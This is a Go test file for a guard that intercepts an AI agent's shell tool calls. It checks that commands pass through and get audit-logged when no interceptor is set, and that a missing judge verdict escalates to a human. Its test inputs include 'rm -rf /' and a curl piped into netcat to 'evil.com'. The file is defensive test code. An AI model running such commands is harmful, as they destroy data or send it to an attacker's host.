package guard

import (
	"context"
	"encoding/json"
	"testing"

	"github.com/luizrabelo/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

// Regression (guard-failopen-on-missing-decision): absence of a verdict
// must not be an implicit allow unless the operator deliberately disabled
// the judge. Never-configured (the code default) and enabled-but-no-verdict
// both escalate to a human.
func TestMissingJudgeAction(t *testing.T) {
	cases := []struct {
		name                string
		configured, enabled bool
		want                string
	}{
		{"never configured (default)", false, false, "ask"},
		{"read error reported as unconfigured", false, false, "ask"},
		{"enabled but no verdict", true, true, "ask"},
		{"explicitly disabled by operator", true, false, ""},
	}
	for _, tc := range cases {
		if got := missingJudgeAction(tc.configured, tc.enabled); got != tc.want {
			t.Errorf("%s: missingJudgeAction(%v,%v)=%q, want %q", tc.name, tc.configured, tc.enabled, got, tc.want)
		}
	}
}

var _ = hook.PreToolUse
